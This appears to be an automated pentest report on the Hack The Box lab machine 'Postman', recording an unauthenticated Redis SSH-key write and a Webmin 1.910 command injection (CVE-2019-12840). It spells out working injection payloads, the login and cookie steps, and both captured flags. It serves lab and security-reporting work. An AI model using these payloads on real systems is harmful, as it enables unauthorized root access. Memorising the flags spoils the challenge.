# Postman (HTB machine 215)

- **Difficulty** 43 (Easy), Linux
- **Started** 2026-11-27T10:04:41Z, IP `10.129.2.1`
- **ArTeX task** 121
- **User flag** `978dde143c1a0443341dd15669ccf530` — accepted
- **Root flag** `8ca9a289602f933fd3d509e49a5c7de6` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 84 blobs referencing `10.129.2.1`.
- ArTeX task `121`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Unauthenticated Redis on 10.129.2.1:6379 permitted arbitrary file write into /var/lib/redis/.ssh/authorized_keys, yielding SSH access as user redis (initial foothold on HTB Postman). (finding #241, `unauthenticated-service`)
  - **critical** — Webmin 1.910 on 10.129.2.1:10000 is vulnerable to authenticated OS command injection (CVE-2019-12840) in package-updates/update.cgi; as user Matt we executed commands as root and read both user.txt and root.txt. (finding #242, `os-command-injection`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.2.1 (HTB "Postman"; Linux Postman 4.15.0-58-generic #64-Ubuntu x86_64). (finding #241)
- Interface: TCP/6379, Redis protocol (RESP), unauthenticated (PING answered +PONG with no AUTH). (finding #241)
- Affected directives: CONFIG GET/SET dir, CONFIG SET dbfilename, SET, SAVE. (finding #241)
- Resulting artifacts on target: /var/lib/redis/.ssh/ (created by the daemon during SAVE), /var/lib/redis/.ssh/authorized_keys. (finding #241)
- Related but distinct: TCP/10000 Webmin 1.910 (CVE-2019-12840) used for privilege escalation — reported separately as finding #242. (finding #241)
- Asset: 10.129.2.1, TCP/10000 (HTTPS), Webmin 1.910 on Postman (Ubuntu Linux 18.04.3). (finding #242)
- Interface: POST /package-updates/update.cgi, parameter u (with mode=new and confirm=1); reachable after POST /session_login.cgi. (finding #242)
- Code path: update.cgi → package_install() (package-updates-lib.pl) → software::update_system_install() (software/apt-lib.pl) → open_execute_command(). (finding #242)
- Any authenticated Webmin user; the CGI executes as root. (finding #242)
- Related but distinct defect already reported on this task: finding 241 (unauthenticated Redis on :6379 used for the initial foothold); it is not part of this issue. The Redis shell was only used as an out-of-band reader for artifacts written by this injection. (finding #242)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #241 (high, `unauthenticated-service`) — Unauthenticated Redis on 10.129.2.1:6379 permitted arbitrary file write into /var/lib/redis/.ssh/authorized_keys, yielding SSH access as user redis (initial foothold on HTB Postman).**
- **Enumeration / affected scope:** (1) Asset: 10.129.2.1 (HTB "Postman"; Linux Postman 4.15.0-58-generic #64-Ubuntu x86_64). (2) Interface: TCP/6379, Redis protocol (RESP), unauthenticated (PING answered +PONG with no AUTH). (3) Affected directives: CONFIG GET/SET dir, CONFIG SET dbfilename, SET, SAVE. (4) Resulting artifacts on target: /var/lib/redis/.ssh/ (created by the daemon during SAVE), /var/lib/redis/.ssh/authorized_keys. (5) Related but distinct: TCP/10000 Webmin 1.910 (CVE-2019-12840) used for privilege escalation — reported separately as finding #242.
- **Attack path:** Redis on 10.129.2.1:6379 (HTB "Postman") is exposed with no authentication and allows CONFIG SET dir / CONFIG SET dbfilename, so an unauthenticated attacker can make the daemon dump its RDB contents to an arbitrary path writable by the redis user. In this run that was used to write /var/lib/redis/.ssh/authorized_keys, planting an attacker-controlled SSH public key and yielding an interactive shell as user redis — the initial foothold on the box.
- **Key reproduction steps:** (1) Confirm Redis is open and unauthenticated: nmap -Pn -p22,80,6379,10000 --min-rate 3000 -T4 10.129.2.1 → 6379/tcp open redis; PING over raw TCP returns +PONG with no AUTH. (2) Generate an RSA key pair locally (here via paramiko.RSAKey.generate(2048) because ssh-keygen was absent in the container); keep id_rsa (private) and id_rsa.pub (public). (3) Point Redis at the target's .ssh directory and plant the key, then persist with SAVE (script in PoC below): (4) SSH in as redis using the private key (paramiko in this run; redis has /bin/bash in /etc/passwd) and confirm: id → uid=107(redis), hostname → Postman.
- **Outcome / measured impact:** 5 of 5 Redis commands accepted unauthenticated: PING → +PONG, CONFIG SET dir, CONFIG SET dbfilename, SET, SAVE → +OK (0 auth failures). 1 of 1 SSH logins with the planted key succeeded → uid=107(redis) gid=114(redis) groups=114(redis), hostname → Postman. 1 attacker key written (501-byte authorized_keys at /var/lib/redis/.ssh/authorized_keys). Directly readable as redis: /opt/id_rsa.bak (1743-byte encrypted RSA key, mode -rwxr-xr-x), /var/lib/redis/.bash_history, /etc/passwd. /home/Matt/user.txt (33 bytes, mode 660 Matt:Matt) was not readable by redis, confirming the permission boundary. Proof basis: executed live against the target on 2026-11-27 (~10:06 UTC).

**Finding #242 (critical, `os-command-injection`) — Webmin 1.910 on 10.129.2.1:10000 is vulnerable to authenticated OS command injection (CVE-2019-12840) in package-updates/update.cgi; as user Matt we executed commands as root and read both user.txt and root.txt.**
- **Enumeration / affected scope:** (1) Asset: 10.129.2.1, TCP/10000 (HTTPS), Webmin 1.910 on Postman (Ubuntu Linux 18.04.3). (2) Interface: POST /package-updates/update.cgi, parameter u (with mode=new and confirm=1); reachable after POST /session_login.cgi. (3) Code path: update.cgi → package_install() (package-updates-lib.pl) → software::update_system_install() (software/apt-lib.pl) → open_execute_command(). (4) Any authenticated Webmin user; the CGI executes as root. (5) Related but distinct defect already reported on this task: finding 241 (unauthenticated Redis on :6379 used for the initial foothold); it is not part of this issue. The Redis shell was only used as an out-of-band reader for artifacts written by this injection.
- **Attack path:** Webmin 1.910 on 10.129.2.1:10000 (HTTPS, Ubuntu Linux 18.04.3) contains an authenticated OS command injection in /package-updates/update.cgi (CVE-2019-12840). An authenticated Webmin user (Matt) can place shell metacharacters in the u (package) parameter; the value is concatenated into an apt-get -y install <name> command string that is executed by the shell. Because Webmin's CGI runs as root, this yields command execution as uid=0, which was used to copy and read both user.txt and root.txt.
- **Key reproduction steps:** (1) Prime the Webmin session with the testing=1 cookie, then log in as Matt (password <password omitted>): POST https://10.129.2.1:10000/session_login.cgi with body user=Matt&pass=<redacted> → 302 Location: https://10.129.2.1:10000/ and Set-Cookie: <redacted> hex>. Without the primer the server answers 500 Error - No cookies. (2) Confirm the version string: the authenticated page reports Install Packages - Webmin 1.910 on Postman. (Ubuntu Linux 18.04.3). (3) Inject an identity command: POST https://10.129.2.1:10000/package-updates/update.cgi with body u=x;id>id.out;echo/apt&mode=new&confirm=1. The response contains Installing package(s) with command apt-get -y install x;id>id.out;echo. (4) Read the artifact: /usr/share/webmin/package-updates/id.out (39 bytes, root:root) contains uid=0(root) gid=0(root) groups=0(root). (5) Exfiltrate the root flag over the same channel, using only .. (no slashes) so the payload survives split(//): u=x;cd ..;cd ..;cd ..;cd ..;cd root;cp root.txt ..;echo/apt → the file appears as /root.txt (33 bytes, world-readable). (6) Exfiltrate the user flag: u=x;cd ..;cd ..;cd ..;cd ..;ls>rls.out;cd home;ls>hls.out;cd Matt;ls>mls.out;cp user.txt ..;echo/apt copies /home/Matt/user.txt to /home/user.txt; a second payload u=x;cd ..;cd ..;cd ..;cd ..;cd home;chmod 644 user.txt;echo/apt makes it readable, then read /home/user.txt. (7) Read /root.txt and /home/user.txt from the unprivileged Redis shell (or any low-priv channel) — both flags are world-readable after the root-level copies.
- **Outcome / measured impact:** 3 of 3 purpose-built injection payloads executed as uid=0: (1) id > id.out, (2) copying /root/root.txt, (3) the /home/Matt/user.txt copy/chmod sequence. Two of these produced the two target flags: root.txt = <hex omitted> (33 bytes, read from /root.txt created by the root-level cp) user.txt = <hex omitted> (33 bytes, read from /home/user.txt, mode set to 644 by a root-level chmod) Diagnostic payloads also ran as root: pwd > /w1.out wrote 2 bytes (the string /) to the filesystem root, and ls listings of /, /home and /home/Matt were written to files — proving the shell reached / and root-owned directories. Defense blocked: nothing. Every well-formed payload reached open_execute_command. The only failures were self-inflicted: payloads containing a / before the /apt delimiter were truncated by split(/\//) in update.cgi, which still executed the surviving prefix as root. Proof basis: executed live against 10.129.2.1 (see Evidence).

### Privilege escalation

- **Finding #241 (high) — Unauthenticated Redis on 10.129.2.1:6379 permitted arbitrary file write into /var/lib/redis/.ssh/authorized_keys, yielding SSH access as user redis (initial foothold on HTB Postman).:** Redis on 10.129.2.1:6379 (HTB "Postman") is exposed with no authentication and allows CONFIG SET dir / CONFIG SET dbfilename, so an unauthenticated attacker can make the daemon dump its RDB contents to an arbitrary path writable by the redis user. In this run that was used to write /var/lib/redis/.ssh/authorized_keys, planting an attacker-controlled SSH public key and yielding an interactive shell as user redis — the initial foothold on the box.
- **Finding #242 (critical) — Webmin 1.910 on 10.129.2.1:10000 is vulnerable to authenticated OS command injection (CVE-2019-12840) in package-updates/update.cgi; as user Matt we executed commands as root and read both user.txt and root.txt.:** Webmin 1.910 on 10.129.2.1:10000 (HTTPS, Ubuntu Linux 18.04.3) contains an authenticated OS command injection in /package-updates/update.cgi (CVE-2019-12840). An authenticated Webmin user (Matt) can place shell metacharacters in the u (package) parameter; the value is concatenated into an apt-get -y install <name> command string that is executed by the shell. Because Webmin's CGI runs as root, this yields command execution as uid=0, which was used to copy and read both user.txt and root.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 215).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=121` has status `done`, completed `2026-11-27T10:13:33.655787+00:00`.
- Findings recorded for this task: 2 (finding IDs #241, #242).

### Source references

- Queue entry: `notes/queue.json` (id 215, slug `postman-215`, state `solved`, retired `true`).
- Task record: `data/tasks/121/` (19 files; task name `HTB Postman (10.129.2.1)`).
- Local ARTEX task DB findings: #241, #242.
- Captured transcripts: `data/transcripts/conv-242.jsonl`, `data/transcripts/conv-243.jsonl`, `data/transcripts/exp121-planner.jsonl`, `data/transcripts/exp121-worker-i1571.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 84 blobs referencing `10.129.2.1`.
- Historical ARTEX run log: `.work/logs/box-215.log` (main checkout).
